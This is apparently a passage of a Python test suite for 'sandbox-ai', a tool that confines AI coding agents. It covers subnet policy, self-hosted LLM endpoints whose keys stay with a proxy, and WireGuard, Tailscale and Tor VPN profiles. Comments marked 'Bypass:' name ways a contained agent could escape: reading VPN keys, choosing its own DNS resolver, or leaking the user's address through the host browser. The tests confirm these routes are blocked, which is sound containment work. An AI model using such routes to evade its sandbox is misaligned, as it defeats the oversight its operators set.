    network = m.plan()["sandbox_network"]["ipv4"]
    assert network["subnet"] == "10.200.0.0/24" and network["from"].startswith("the administrator's policy")
    assert m.plan("--subnet", "10.200.9.0/24")["sandbox_network"]["ipv4"]["subnet"] == "10.200.9.0/24"
    m.refused("--subnet", "10.20.0.0/24", match="lies outside the networks the administrator's policy allows")
    run = m.run()
    if m.backend == "podman":
        assert "-a,10.200.0.100,-n,24,-g,10.200.0.2" in network_value(run)
    else:
        assert "--cidr=10.200.0.0/24" in run.slirp
    # Neither a project file nor your defaults widen it.
    m.project_file({"options": ["--subnet", "10.20.0.0/24"]})
    m.refused(match="--subnet 10.20.0.0/24 lies outside")
    m.project_file({"options": []})
    path = defaults_json({"subnet": "172.20.0.0/16"})
    m.refused(match=f"--subnet 172.20.0.0/16 \\(from {path}\\) lies outside")


@subnet
def policy_forbids_choosing(m):
    m.policy(forbid=["--subnet"], subnet="10.200.0.0/24")
    assert m.plan()["sandbox_network"]["ipv4"]["subnet"] == "10.200.0.0/24"  # the policy's own is no choice
    m.refused("--subnet", "10.200.0.0/24", match="--subnet is not allowed")
    m.project_file({"options": ["-sn", "10.201.0.0/24"]})  # the short form too
    m.refused(match="--subnet is not allowed")


@subnet
def remembered_approval_inside_the_subnet_is_skipped(m):
    approved = Path(os.environ["HOME"]) / ".config/sandbox-ai/approved.json"
    approved.parent.mkdir(parents=True)
    approved.write_text(json.dumps({str(m.work): {"hosts": [], "tcp": ["10.20.0.9:8443", "192.0.2.9:8443"]}}))
    approved.chmod(0o600)
    plan = m.plan("--subnet", "10.20.0.0/24")
    assert plan["allow_tcp"] == ["192.0.2.9:8443"]
    assert "not applied, inside the sandbox's own network: 10.20.0.9:8443" in m.run("--subnet", "10.20.0.0/24").err


# --- LLM servers (--llm NAME[:MODEL]) ---------------------------------------------------------------------------

LLM, llm_case = scenarios()
LLM_KEY = "sk-matrix-llm-key-0123456789abcdef"
PLACEHOLDER = "sandbox-ai-llm-key-placeholder"


def llm_endpoint(m, name="gpu", **record):
    """An endpoint in the host's store as `sandbox-ai llm add` keeps it, its key in the secret store (files)."""
    m.monkeypatch.setenv("SANDBOX_AI_SECRETS", "file")
    module = s.load_llm_module()
    store = module.load_store()
    store["endpoints"][name] = {"kind": "ollama", "url": "http://10.0.0.5:11434", "model": "qwen3:8b",
                                "api_key_secret": "LLM_KEY", **record}
    module.save_store(store)
    module.load_secret_store_module().FileStore().set("LLM_KEY", LLM_KEY)
    return module


@llm_case
def llm_opens_exactly_its_server(m):
    llm_endpoint(m)
    plan = m.plan("--llm", "gpu", "--no-provider-defaults")
    assert plan["https_hosts"] == [] and plan["allow_tcp"] == ["10.0.0.5:11434"] and plan["auth_mode"] == "none"
    assert plan["llm"]["opens"] == "10.0.0.5:11434" and plan["llm"]["key_secret"] == "LLM_KEY"
    run = m.run("--llm", "gpu", "--no-provider-defaults")
    assert "ip daddr 10.0.0.5 tcp dport 11434 accept" in run.firewall and "dport 443" not in run.firewall
    assert run.proxy["allow"]["https"] == [] and run.proxy["allow"]["tcp"] == [["10.0.0.5", 11434]]
    # Without --no-provider-defaults the agent's provider stays reachable as well.
    assert m.plan("--llm", "gpu")["https_hosts"] == provider(m)


@llm_case
def llm_key_stays_with_the_proxy(m):
    llm_endpoint(m, headers={"CF-Access-Client-Secret": "LLM_KEY"})
    plan = m.plan("--llm", "gpu")
    run = m.run("--llm", "gpu")
    entry = run.proxy["llm"][0]
    assert entry["key"] == LLM_KEY and entry["headers"] == [["CF-Access-Client-Secret", LLM_KEY]]
    assert entry["addresses"] == ["10.0.0.5"] and entry["placeholder"] == PLACEHOLDER
    for where in (json.dumps(run.config), run.err, json.dumps(plan), "\n".join(run.home_text.values()),
                  run.files["hosts"], run.firewall):
        assert LLM_KEY not in where
    assert PLACEHOLDER in json.dumps(run.config["env"]) + "\n".join(run.home_text.values())


@llm_case
def llm_agent_configuration(m):
    llm_endpoint(m)
    run = m.run("--llm", "gpu:qwen3-coder:30b")
    if m.agent == "claude":
        assert run.env["ANTHROPIC_BASE_URL"] == "http://10.0.0.5:11434" and run.env["ANTHROPIC_API_KEY"] == ""
        assert run.env["ANTHROPIC_AUTH_TOKEN"] == PLACEHOLDER and run.env["ANTHROPIC_MODEL"] == "qwen3-coder:30b"
        assert json.loads(run.home_text[".claude/settings.json"])["skipWebFetchPreflight"] is True
        assert json.loads(run.home_text[".claude.json"])["hasCompletedOnboarding"] is True
    elif m.agent == "codex":
        profile = run.home_text[".codex/sandbox-ai-llm.config.toml"]
        assert 'base_url = "http://10.0.0.5:11434/v1"' in profile and 'model = "qwen3-coder:30b"' in profile
        # A server of your own: the provider waits an hour for a long prefill (llm.LOCAL_WAIT).
        assert "\nstream_idle_timeout_ms = 3600000\n" in profile.partition("[model_providers.")[2].partition("\n[")[0]
        assert run.config["command"][1:3] == ["--profile", "sandbox-ai-llm"] and run.env["SANDBOX_AI_LLM_KEY"] == PLACEHOLDER
    else:
        config = json.loads(run.home_text[".config/opencode/sandbox-ai-llm.json"])
        assert run.env["OPENCODE_CONFIG"] == "/root/.config/opencode/sandbox-ai-llm.json"
        # A server of your own: an hour for the response headers and each chunk, no limit for the whole request.
        assert config["provider"]["llm-gpu"]["options"] == {"baseURL": "http://10.0.0.5:11434/v1", "apiKey": PLACEHOLDER,
                                                            "timeout": False, "headerTimeout": 3_600_000,
                                                            "chunkTimeout": 3_600_000}
        assert config["model"] == "llm-gpu/qwen3-coder:30b"
    assert not any(s.AUTH_TARGETS[m.agent] == name for name in run.home_files)  # no cloud login handed over


@llm_case
def llm_claude_needs_the_anthropic_api(m):
    llm_endpoint(m, kind="openai-compatible", url="https://gw.example.org")
    if m.agent == "claude":
        # (a server without the Messages API: the connection proxy translates - unless that is switched off)
        # (translation off: said in a WARNING, the start goes on, nothing is translated)
        assert m.plan("--llm", "gpu", "--llm-translate", "never")["llm"]["translation"] is None
        assert m.plan("--llm", "gpu")["llm"]["translation"] == {"api": "anthropic-messages", "to": "openai-chat",
                                                                "policy": "auto"}
        llm_endpoint(m, kind="openai-compatible", url="https://gw.example.org", anthropic=True)
        assert m.plan("--llm", "gpu")["llm"]["translation"] is None
    assert m.plan("--llm", "gpu")["llm"]["api"] == {"claude": "anthropic-messages", "codex": "openai-responses",
                                                    "opencode": "openai-chat"}[m.agent]


@llm_case
def llm_at_openrouter(m):
    """OpenRouter as `sandbox-ai llm add openrouter -k openai-compatible -u https://openrouter.ai/api/v1 -s SECRET -m
    MODEL` keeps it (the help's section OpenRouter): only openrouter.ai, only below /api; Codex and OpenCode at
    https://openrouter.ai/api/v1, Claude Code (OpenRouter's Anthropic-compatible API, with or without -a) at
    https://openrouter.ai/api; the key stays with the proxy."""
    record = {"kind": "openai-compatible", "url": "https://openrouter.ai/api", "model": "anthropic/claude-sonnet-4.5"}
    llm_endpoint(m, name="openrouter", **record)  # (0.2.72: Claude Code works without -a: OpenRouter's host says it has the API)
    plan = m.plan("--llm", "openrouter", "--no-provider-defaults")
    assert plan["https_hosts"] == ["openrouter.ai"] and plan["llm"]["http_rule"] == "openrouter.ai * /api/**"
    assert plan["llm"]["agent_url"] == ("https://openrouter.ai/api" if m.agent == "claude"
                                        else "https://openrouter.ai/api/v1")
    run = m.run("--llm", "openrouter", "--no-provider-defaults")
    if m.agent == "claude":
        assert run.env["ANTHROPIC_BASE_URL"] == "https://openrouter.ai/api"
        assert run.env["ANTHROPIC_MODEL"] == "anthropic/claude-sonnet-4.5"
    assert run.proxy["llm"][0]["key"] == LLM_KEY and LLM_KEY not in json.dumps(run.config)


@llm_case
def llm_name_is_pinned_on_its_port(m):
    name = "llm.example.org"
    llm_endpoint(m, url=f"https://{name}:8443/team")
    run = m.run("--llm", "gpu", "--no-provider-defaults")
    assert f"{address(name)} {name}" in run.files["hosts"] and name in run.config["pinned"]
    assert f"ip daddr {address(name)} tcp dport 8443 accept" in run.firewall and "dport 443" not in run.firewall
    rule = run.proxy["http_rules"][0]
    assert rule["host"] == name and rule["path"] == "/team/**" and rule["addresses"] == [address(name)]
    assert run.proxy["llm"][0]["prefix"] == "/team" and run.proxy["llm"][0]["addresses"] == [address(name)]
    # A name that resolves to a public address gets no plain http.
    llm_endpoint(m, url=f"http://{name}:8000")
    m.refused("--llm", "gpu", match=f"plain http to {address(name)}")


@llm_case
def llm_on_the_hosts_loopback(m):
    llm_endpoint(m, url="http://localhost:11434")
    if m.backend == "bwrap":
        m.refused("--llm", "gpu", match="only the Podman backend")
        return
    plan = m.plan("--llm", "gpu")
    assert plan["host_ports"] == [11434] and plan["llm"]["agent_url"].startswith("http://127.0.0.1:11434")
    run = m.run("--llm", "gpu")
    assert run.proxy["llm"][0]["addresses"] == ["127.0.0.1"] and "tcp dport != { 11434 } return" in run.firewall


@llm_case
def llm_killswitch_keeps_exactly_the_server(m):
    """sandbox-ai net cut RUN api: the supervisor learns the --llm server as the start opened it - its address and
    port, or the host's port it listens on - and the provider's hosts only while the run reaches them."""
    llm_endpoint(m)
    killswitch = m.run("--llm", "gpu", "--no-provider-defaults").config["killswitch"]
    assert killswitch["api"] == {"https": [], "tcp": [["10.0.0.5", 11434]], "loopback": [], "names": []}
    killswitch = m.run("--llm", "gpu").config["killswitch"]
    assert killswitch["api"]["tcp"] == [["10.0.0.5", 11434]] and killswitch["api"]["names"] == provider(m)
    if m.backend == "podman":
        llm_endpoint(m, url="http://localhost:11434")
        killswitch = m.run("--llm", "gpu", "--no-provider-defaults").config["killswitch"]
        assert killswitch["api"]["loopback"] == [11434] and killswitch["host_ports"] == [11434]
        assert killswitch["api"]["tcp"] == []


@llm_case
def llm_refusals(m):
    llm_endpoint(m)
    m.refused("--llm", "gpu", "--no-proxy", match="drop --no-proxy")
    m.refused("--llm", "gpu", "--offline", match="--offline conflicts|drop --offline")
    m.refused("--llm", "nope", match="no LLM endpoint nope")
    m.refused("--llm", "gpu:bad model", match="--llm expects NAME")
    llm_endpoint(m, api_key_secret="MISSING")
    m.refused("--llm", "gpu", match="no secret MISSING")
    llm_endpoint(m, model=None, api_key_secret=None)
    m.refused("--llm", "gpu", match="name a model")
    assert m.plan("--llm", "gpu:m", "--no-proxy")["proxy"]["enabled"] is False  # no key: no proxy needed
    if m.agent == "codex":
        m.refused("--llm", "gpu:m", "--", "--profile", "x", match="drop -p/--profile")
    if m.agent == "opencode":
        config = m.private_file("oc.json", "{}")
        m.refused("--llm", "gpu:m", "--local-config", str(config), match="drop --local-config")
    if m.agent == "claude":
        m.monkeypatch.setenv("ANTHROPIC_MODEL", "x")
        m.refused("--llm", "gpu:m", "--env", "ANTHROPIC_MODEL", match="--llm sets ANTHROPIC_MODEL")


@llm_case
def llm_policy_and_project_file(m):
    llm_endpoint(m)
    m.project_file({"options": ["--llm", "gpu:from-the-file", "--no-provider-defaults"]})
    plan = m.plan()
    assert plan["llm"]["model"] == "from-the-file" and plan["https_hosts"] == []
    assert m.plan("--llm", "gpu:mine")["llm"]["model"] == "mine"  # the command line wins
    m.policy(forbid=["--llm"])
    m.refused(match="--llm is not allowed by the administrator's policy")
    m.policy(allow_within=["192.168.0.0/16"], allow_hosts=["*.corp.example"])
    m.refused("--no-config", "--llm", "gpu", match="10.0.0.5 lies outside the networks")
    llm_endpoint(m, url="https://llm.example.org:8443")
    m.refused("--no-config", "--llm", "gpu", match="llm.example.org is not among the hosts")
    llm_endpoint(m, url="https://llm.corp.example:8443")
    assert m.plan("--no-config", "--llm", "gpu")["llm"]["opens"].startswith("llm.corp.example:8443")


@llm_case
def llm_behind_its_vpn(m):
    """An endpoint added with --vpn: --llm starts the sandbox behind that VPN, and the server's name is resolved
    through the tunnel (a name only the VPN's resolver knows works), pinned and opened on its port alone."""
    m.vpn_profile()
    name = "llm.corp.example"
    llm_endpoint(m, url=f"https://{name}:8443", vpn="corp")
    if m.backend == "bwrap":
        m.refused("--llm", "gpu", match=r"--vpn corp \(from --llm gpu\) needs the Podman backend")
        return
    plan = m.plan("--llm", "gpu")
    assert plan["vpn"]["profile"] == "corp" and plan["llm"]["vpn"] == "corp"
    record = m.fake_vpn()
    run = m.run("--llm", "gpu", "--no-provider-defaults")
    assert "--llm gpu is reached through the VPN profile corp: the sandbox starts behind it" in run.err
    _, data = record.containers[0]
    assert data["resolve"] == [name]  # through the tunnel, not by the host
    assert f"{vpn_address(name)} {name}" in run.files["hosts"] and address(name) not in run.files["hosts"]
    assert f"ip daddr {vpn_address(name)} tcp dport 8443 accept" in run.firewall and "dport 443" not in run.firewall
    assert run.proxy["llm"][0]["addresses"] == [vpn_address(name)]
    # The same --vpn given as well is fine; another one is refused: a sandbox has one VPN.
    assert m.plan("--llm", "gpu", "--vpn", "corp")["vpn"]["profile"] == "corp"
    m.refused("--llm", "gpu", "--vpn", "home", match="this start has --vpn home; a sandbox has one VPN")
    m.policy(forbid=["--vpn"])
    m.refused("--llm", "gpu", match="--vpn is not allowed by the administrator's policy .*; --llm gpu is reached "
                                    "through it")
    m.policy(require_vpn=["corp"])
    assert m.plan("--llm", "gpu")["vpn"]["profile"] == "corp"  # the endpoint's VPN satisfies the policy
# --- VPN ----------------------------------------------------------------------------------------------------------------

VPN, vpn = scenarios()
NO_BWRAP = "--vpn needs the Podman backend"


@vpn
def vpn_plan_shows_the_profile_never_a_key(m):
    key = m.vpn_profile()
    if m.backend == "bwrap":
        m.refused("--vpn", "corp", match=NO_BWRAP)
        return
    plan = m.plan("--vpn", "corp")
    assert plan["vpn"]["profile"] == "corp" and plan["vpn"]["endpoints"] == ["vpn.example.org:51820"]
    assert plan["vpn"]["interface"].startswith("wg0") and plan["vpn"]["tunnel"] == "full" and plan["vpn"]["ipv6"]
    assert plan["vpn"]["checks"]["on_failure"] == "stop" and plan["vpn"]["checks"]["ip_echo"] == m.vpn.ECHO_GENERIC
    assert key not in json.dumps(plan) and "VPN_CORP" not in json.dumps(plan)
    assert m.plan()["vpn"] is None and m.plan("-vp", "corp", "-vc", "warn")["vpn"]["checks"]["on_failure"] == "warn"


@vpn
def vpn_start_sends_everything_through_the_tunnel(m):
    key = m.vpn_profile()
    if m.backend == "bwrap":
        m.refused("--vpn", "corp", match=NO_BWRAP)
        return
    record = m.fake_vpn()
    run = m.run("--vpn", "corp", "--allow-pypi")
    a = run.a
    # The pod comes first, with the tunnel in it; the agent joins that pod.
    assert record.podman[0][-3:] == ["image", "exists", m.vpn.VPN_IMAGE]
    create = record.podman[1]
    assert create[1:3] == ["pod", "create"] and create[create.index("--name") + 1] == a.vpn_pod
    command, data = record.containers[0]
    assert command[command.index("--pod") + 1] == a.vpn_pod and command[command.index("--name") + 1] == f"{a.vpn_pod}-vpn"
    assert key not in " ".join(command) and data["secrets"]["private_key"] == key
    # The agent's names are resolved through the tunnel, not by the host.
    assert sorted(data["resolve"]) == sorted(s.allowed_hosts(a))
    for host in s.allowed_hosts(a):
        assert f"{vpn_address(host)} {host}" in run.files["hosts"] and address(host) not in run.files["hosts"]
    # The tunnel's own packets pass the agent's firewall, unredirected; nothing else changes there.
    assert "  meta mark 0xca6c accept\n  jump runtime" in run.firewall and "  meta mark 0xca6c return" in run.firewall
    # Bypass: the agent reading the VPN's files. Neither the profile, the state, the runtime nor a key reach it.
    for text in (run.joined, json.dumps(run.config), *run.files.values()):
        assert key not in text and "sandbox-ai/vpn" not in text and "vpn_runtime" not in text
    assert "vpn: corp: wireguard (kernel, wg0) is up; endpoints 198.51.100.7:51820; kill switch on" in run.err
    record_line = json.loads((a.log_dir.expanduser() / "vpn.jsonl").read_text().splitlines()[-1])
    assert record_line["failures"] == [] and record_line["host"]["ipv4"] == "198.18.200.1"
    assert key not in json.dumps(record_line)
    # Afterwards the tunnel is closed and the pod removed.
    assert record.closed and record.podman[-1][1:3] == ["pod", "rm"] and record.podman[-1][-1] == a.vpn_pod


@vpn
def vpn_lookups_go_to_the_vpns_resolvers(m):
    m.vpn_profile()
    if m.backend == "bwrap":
        m.refused("--vpn", "corp", "--dns", match=NO_BWRAP)
        return
    assert m.plan("--vpn", "corp", "--dns")["nameservers"] == ["10.66.0.1", "fd00:66::1"]
    assert m.plan("--vpn", "corp")["nameservers"] == []  # without --dns the names stay pinned, as always
    m.fake_vpn()
    run = m.run("--vpn", "corp", "--dns")
    assert run.files["resolv.conf"] == "nameserver 10.66.0.1\nnameserver fd00:66::1\n"
    assert "ip daddr 10.66.0.1 udp dport 53 accept" in run.firewall and "ip6 daddr fd00:66::1 tcp dport 53 accept" in run.firewall
    assert "1.1.1.1" not in run.firewall and "8.8.8.8" not in run.firewall
    # Bypass: agent-controlled DNS. A resolver of its own choosing cannot be configured next to the VPN.
    m.refused("--vpn", "corp", "--nameserver", "9.9.9.9", match="--nameserver conflicts with --vpn")


@vpn
def vpn_failed_checks_stop_the_start(m):
    m.vpn_profile()
    if m.backend == "bwrap":
        m.refused("--vpn", "corp", "--vpn-check", "warn", match=NO_BWRAP)
        return
    leak = {"ipv4": {"ip": "198.18.200.1", "vpn": None, "url": "https://api64.ipify.org/?format=json"}}
    m.fake_vpn(inside=leak)
    m.refused("--vpn", "corp", match=r"the checks failed, the start is stopped \(IPv4: the internet sees this host's own "
                                     r"address 198.18.200.1")
    run = m.run("--vpn", "corp", "--vpn-check", "warn")
    assert "FAILED: IPv4: the internet sees this host's own address 198.18.200.1" in run.err


@vpn
def vpn_ipv6_is_blocked_when_the_tunnel_has_only_ipv4(m):
    m.vpn_profile(text=VPN_CONFIG.replace(", fd00:66::2/128", "").replace(", ::/0", "").replace(", fd00:66::1", ""))
    if m.backend == "bwrap":
        m.refused("--vpn", "corp", match=NO_BWRAP)
        return
    plan = m.plan("--vpn", "corp")
    assert plan["vpn"]["ipv6"] is False and plan["vpn"]["dns"] == ["10.66.0.1"]
    v4 = {"ipv6": False, "full6": False, "dns": ["10.66.0.1"]}
    m.fake_vpn(tunnel=v4, inside={"ipv6": {"error": "Operation not permitted", "kind": "blocked"}})
    assert "check: IPv6: blocked (the VPN carries none)" in m.run("--vpn", "corp").err
    # An IPv6 address that answers anyway went past the tunnel.
    m.fake_vpn(tunnel=v4, inside={"ipv6": {"ip": "2001:db8:aa::1", "vpn": None, "url": "https://x.example/"}})
    m.refused("--vpn", "corp", match="IPv6: 2001:db8:aa::1 answered although the VPN carries no IPv6")


@vpn
def vpn_in_the_project_file(m):
    m.vpn_profile()
    m.project_file({"options": ["--vpn", "corp", "--vpn-check", "warn"]})
    if m.backend == "bwrap":
        m.refused(match=NO_BWRAP)
        return
    plan = m.plan()
    assert plan["vpn"]["profile"] == "corp" and plan["vpn"]["checks"]["on_failure"] == "warn"
    m.project_file({"options": ["--vpn", "missing"]})
    m.refused(match="no VPN profile missing")


@vpn
def vpn_policy_requires_or_forbids_it(m):
    m.vpn_profile()
    m.policy(require_vpn=True)
    m.refused(match="The administrator's policy requires a VPN")
    assert m.plan("--offline")["offline"]  # without network nothing needs a tunnel
    if m.backend == "bwrap":
        m.refused("--vpn", "corp", match=NO_BWRAP)
    else:
        assert m.plan("--vpn", "corp")["vpn"]["profile"] == "corp"
        m.refused("--vpn", "corp", "--vpn-check", "warn", match="--vpn-check warn: the administrator's policy requires")
        m.policy(require_vpn=["other"])
        m.refused("--vpn", "corp", match="--vpn corp is not among the VPN profiles the administrator's policy allows")
    m.policy(forbid=["--vpn"])
    m.refused("--vpn", "corp", match="--vpn is not allowed by the administrator's policy")
    m.project_file({"options": ["--vpn", "corp"]})
    m.refused(match="--vpn is not allowed")
    m.policy(forbid=["--vpn-check=warn"])
    m.refused("--vpn", "corp", "--vpn-check", "warn", match="--vpn-check=warn is not allowed")


@vpn
def vpn_tailscale_tailnet_and_exit_node(m):
    m.vpn_profile("ts", None, "--auth-key-secret", "TS_KEY")
    if m.backend == "bwrap":
        m.refused("--vpn", "ts", match=NO_BWRAP)
        return
    plan = m.plan("--vpn", "ts")
    assert plan["allow"] == ["100.64.0.0/10", "fd7a:115c:a1e0::/48"] and plan["vpn"]["kill_switch"].startswith("none")
    assert plan["vpn"]["checks"]["ip_echo"] == []
    m.vpn.secret_store().FileStore().set("TS_KEY", "tskey-auth-k1-SECRET")
    quad = "100.100.100.100"
    record = m.fake_vpn(tunnel={"interface": "tailscale0", "implementation": "tailscale", "dns": [quad],
                                "full4": False, "full6": False, "endpoints": []},
                        inside={"dns": {"servers": [quad], "configured": True, "routes": {quad: "tailscale0"},
                                        "answers": {quad: True}}})
    run = m.run("--vpn", "ts")
    mark = "meta mark and 0xff0000 == 0x80000"
    assert f"  {mark} accept" in run.firewall and f"  {mark} return" in run.firewall
    assert "ip daddr 100.64.0.0/10 accept" in run.firewall and "ip6 daddr fd7a:115c:a1e0::/48 accept" in run.firewall
    command, data = record.containers[0]
    assert data["secrets"] == {"tailscale_auth_key": "tskey-auth-k1-SECRET"} and "SECRET" not in " ".join(command)
    assert "tskey" not in run.joined + json.dumps(run.config)
    m.policy(allow_within=["10.0.0.0/8"])
    m.refused("--vpn", "ts", match="The tailnet 100.64.0.0/10 lies outside the networks")


TOR_CERT = "AbCdEfGhIjKlMnOpQrStUvWxYz0123456789+/AbCdEfGhIjKlMnOpQrStUvWxYz01234"
TOR_BRIDGES = (f"obfs4 192.0.2.10:443 0123456789ABCDEF0123456789ABCDEF01234567 cert={TOR_CERT} iat-mode=0\n"
               f"obfs4 198.51.100.20:9001 89ABCDEF0123456789ABCDEF0123456789ABCDEF cert={TOR_CERT[::-1]} iat-mode=1\n")


def tor_vpn(m):
    """A Tor profile with SOCKS, two bridges and an exit country, and the facts its container would report."""
    m.monkeypatch.setenv("SANDBOX_AI_SECRETS", "file")
    bridges = m.private_file("bridges.txt", TOR_BRIDGES)
    assert m.vpn.main(["add", "anon", "--tor", "--socks", "--bridges", str(bridges), "--exit-country", "de"],
                      out=lambda line: None) == 0
    rt = m.vpn.runtime()
    tunnel = {"interface": f"TransPort 127.0.0.1:{rt.TOR_TRANS_PORT}", "implementation": "tor", "ipv4": True,
              "ipv6": False, "full4": True, "full6": False, "endpoints": ["2 bridges"], "dns": [rt.TOR_DNS],
              "tor": {"uid": rt.TOR_UID, "bridges": 2, "socks": f"127.0.0.1:{rt.TOR_SOCKS_PORT}"}}
    inside = {"ipv4": {"ip": "185.220.101.5", "vpn": True, "url": rt.TOR_CHECK},
              "ipv6": {"error": "Operation not permitted", "kind": "blocked"},
              "dns": {"servers": [rt.TOR_DNS], "configured": True, "routes": {}, "answers": {rt.TOR_DNS: True},
                      "egress": ["185.220.101.6"], "onion": {"tor": ["10.192.0.7"], "outside": ["10.192.0.7"]}}}
    return rt, tunnel, inside


@vpn
def vpn_tor_sends_every_connection_through_tor(m):
    rt, tunnel, inside = tor_vpn(m)
    if m.backend == "bwrap":
        m.refused("--vpn", "anon", match=NO_BWRAP)
        return
    plan = m.plan("--vpn", "anon", "--dns")
    vpn = plan["vpn"]
    assert vpn["type"] == "tor" and vpn["transparent"] is True and vpn["bridges"] == 2 and vpn["exit_country"] == ["de"]
    assert vpn["socks"].startswith(f"127.0.0.1:{rt.TOR_SOCKS_PORT}") and vpn["dns"] == [rt.TOR_DNS]
    assert plan["nameservers"] == [rt.TOR_DNS] and rt.TOR_VIRTUAL_NET in plan["allow"]
    assert f"meta skuid {rt.TOR_UID}" in vpn["kill_switch"]
    # Bypass: the bridges are the profile's secret. The plan names how many, never which.
    for piece in ("192.0.2.10", "198.51.100.20", TOR_CERT, "VPN_ANON_BRIDGES"):
        assert piece not in json.dumps(plan)
    record = m.fake_vpn(tunnel=tunnel, inside=inside)
    run = m.run("--vpn", "anon", "--dns")
    command, data = record.containers[0]
    assert "--cap-add=SETUID" in command and "--device=/dev/net/tun" not in command
    assert data["secrets"]["tor_bridges"].count("Bridge obfs4 ") == 2 and "192.0.2.10" not in " ".join(command)
    # tor's own connections pass the agent's firewall unredirected; the proxy's go on to tor's TransPort.
    assert f"  meta skuid {rt.TOR_UID} accept" in run.firewall and f"  meta skuid {rt.TOR_UID} return" in run.firewall
    handed = f"  ct status dnat ip daddr 127.0.0.1 tcp dport {rt.TOR_TRANS_PORT} meta skuid {s.PROXY_UID} accept"
    assert run.firewall.index(handed) < run.firewall.index('  oifname "lo" accept')
    assert f"ip daddr {rt.TOR_VIRTUAL_NET} accept" in run.firewall  # .onion names map there
    assert run.files["resolv.conf"] == f"nameserver {rt.TOR_DNS}\n" and f"ip daddr {rt.TOR_DNS} drop" not in run.firewall
    for text in (run.joined, json.dumps(run.config), *run.files.values()):
        assert "192.0.2.10" not in text and TOR_CERT not in text and "vpn_runtime" not in text
    assert (f"vpn: anon: tor (tor, TransPort 127.0.0.1:{rt.TOR_TRANS_PORT}) is up; endpoints 2 bridges; kill switch on"
            in run.err)
    # Without --dns tor's DNSPort stays closed to the agent, as every resolver does.
    m.fake_vpn(tunnel=tunnel, inside=inside)
    run = m.run("--vpn", "anon")
    closed = f"  ip daddr {rt.TOR_DNS} drop"
    assert run.firewall.index(closed) < run.firewall.index('  oifname "lo" accept')
    assert rt.TOR_DNS not in run.files["resolv.conf"]  # the DNS stub's, which answers the pinned names only


@vpn
def vpn_tor_killswitch_counts_everything_past_tor(m):
    """sandbox-ai net cut in a Tor run: only --vpn-bypass-tcp's target is the local network (everything else lies past
    Tor), "api" keeps the provider through Tor, tor's own packets pass the cut chain (its transport)."""
    rt, tunnel, inside = tor_vpn(m)
    if m.backend == "bwrap":
        return
    m.fake_vpn(tunnel=tunnel, inside=inside)
    run = m.run("--vpn", "anon", "--vpn-bypass-tcp", "192.168.1.20:1234")
    killswitch = run.config["killswitch"]
    assert killswitch["tor"] is True and killswitch["bypass"] == [["192.168.1.20", 1234]]
    assert killswitch["vpn_mark"] == f"meta skuid {rt.TOR_UID}"
    cut = {**s.RUNTIME.cut_settings(killswitch), "mode": "remote"}
    assert s.RUNTIME.cut_allows(cut, "192.168.1.20", 1234)
    assert not s.RUNTIME.cut_allows(cut, "192.168.1.21", 1234) and not s.RUNTIME.cut_allows(cut, "10.192.0.7", 443)
    rules = [line for line in s.RUNTIME.cut_rules(cut, killswitch["vpn_mark"]).splitlines()
             if line.startswith("add rule")]
    assert rules[0] == f"add rule inet agent_sandbox cut meta skuid {rt.TOR_UID} return"  # tor's own: before any mode
    api = {**cut, "mode": "api"}
    for host in provider(m):
        for found in run.config["killswitch"]["api"]["https"]:
            assert s.RUNTIME.cut_allows(api, found, 443)
        assert host in killswitch["api"]["names"]


@vpn
def vpn_tor_refusals_and_failed_checks(m):
    rt, tunnel, inside = tor_vpn(m)
    if m.backend == "bwrap":
        m.refused("--vpn", "anon", match=NO_BWRAP)
        return
    # The connection proxy is what hands the agent's connections to tor; without it nothing would get through.
    m.refused("--vpn", "anon", "--no-proxy", match="needs the connection proxy")
    m.refused("--vpn", "anon", "--allow-host-port", str(rt.TOR_SOCKS_PORT), match="Tor listens there")
    m.fake_vpn(tunnel=tunnel, inside={**inside, "ipv4": {"ip": "203.0.113.50", "vpn": False, "url": rt.TOR_CHECK}})
    m.refused("--vpn", "anon", match="the Tor Project says 203.0.113.50 is not a Tor exit")
    run = m.run("--vpn", "anon", "--vpn-check", "warn")
    assert "FAILED: IPv4: the Tor Project says 203.0.113.50 is not a Tor exit" in run.err
    m.policy(allow_within=["10.0.0.0/16"])
    assert rt.TOR_VIRTUAL_NET not in m.plan("--vpn", "anon")["allow"]  # .onion only where the policy allows it


@vpn
def vpn_tor_reaches_nothing_past_tor(m):
    """The incident: a Tor start must reach nothing from your own address. The host's ports (pasta's forwards to your
    loopback, where a proxy, your own Tor or a server that fetches URLs may listen) are refused unless the start
    accepts them; no URL of the agent goes to your browser; the VPN container's checks during the run pass the
    agent's firewall (else they measured the agent's proxy, not Tor)."""
    rt, tunnel, inside = tor_vpn(m)
    if m.backend == "bwrap":
        return
    m.refused("--vpn", "anon", "--allow-host-port", "3000", match="the host's port 3000 would be reached past Tor")
    m.refused("--allow-host-port", "3000", "--vpn-bypass-host-ports", match="--vpn-bypass-host-ports goes with --vpn")
    m.fake_vpn(tunnel=tunnel, inside=inside)
    m.threads.clear()
    run = m.run("--vpn", "anon")
    assert run.run_record["vpn_type"] == "tor" and run.run_record["vpn_bypass_host_ports"] is False
    # Bypass: the agent's xdg-open (an OAuth page, a URL it wants opened) reaching your browser, which would fetch it
    # from your own address. No relay, no question, nothing opened.
    assert "BROWSER" not in run.env and run.bin == [s.PRIVACY_HELPER]  # (the folder is on PATH: no xdg-open in it)
    assert "serve_browser" not in m.threads and str(s.BROWSER_DIR) not in run.joined
    assert run.config["ask"] is True  # the other questions are asked as always
    # The checks during the run: marked, they pass the agent's firewall before tor's DNSPort is closed to it, and
    # are not handed to the connection proxy; the kill switch still sends them through Tor.
    marked = f"  meta mark {rt.CHECK_MARK:#x} accept"
    assert run.firewall.index(marked) < run.firewall.index(f"  ip daddr {rt.TOR_DNS} drop")
    assert run.firewall.index(f"  meta mark {rt.CHECK_MARK:#x} return") < run.firewall.index("redirect to :")
    m.fake_vpn(tunnel=tunnel, inside=inside)
    run = m.run("--vpn", "anon", "--allow-host-port", "3000", "--vpn-bypass-host-ports")
    assert run.run_record["vpn_bypass_host_ports"] is True and "-T,3000" in ",".join(run.create)


@vpn
def vpn_other_than_tor_keeps_the_browser_and_host_ports(m):
    m.vpn_profile()
    if m.backend == "bwrap":
        return
    m.fake_vpn()
    m.threads.clear()
    run = m.run("--vpn", "corp", "--allow-host-port", "3000")
    assert run.run_record["vpn_type"] == "wireguard" and "serve_browser" in m.threads
    assert run.env["BROWSER"] == "/sandbox/session/bin/xdg-open"
    assert f"  meta mark {m.vpn.runtime().CHECK_MARK:#x} accept" in run.firewall


@vpn
def vpn_keys_never_reach_a_sandbox_through_a_mount(m):
    key = m.vpn_profile()
    host = m.tmp / "host"
